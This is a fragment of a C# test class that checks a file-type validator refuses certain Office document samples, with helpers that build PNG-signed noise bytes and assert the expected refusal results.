    /// <summary>A picture's signature and bytes that do not compress, the same each time.</summary>
    private static byte[] Noise(int length)
    {
        var bytes = new byte[length];
        new Random(18).NextBytes(bytes);
        Png.AsSpan(0, 8).CopyTo(bytes);
        return bytes;
    }

    private static Task RefusedAsync(RecordFileRefusal refusal, OfficeSamples document) => RefusedAsync(refusal, document.Build());

    private static async Task RefusedAsync(RecordFileRefusal refusal, byte[] document)
    {
        var check = await CheckAsync(document);

        Assert.Equal((refusal, RecordFileKinds.OfficeDocument, (string?)null), (check.Refusal, check.Kind, check.ContentType));
    }

    private static Task<RecordFileCheck> CheckAsync(OfficeSamples document) => CheckAsync(document.Build());

    private static Task<RecordFileCheck> CheckAsync(byte[] document) =>
        RecordFileTypes.CheckAsync(new MemoryStream(document, writable: false), RecordFileKinds.All, CancellationToken.None);
}
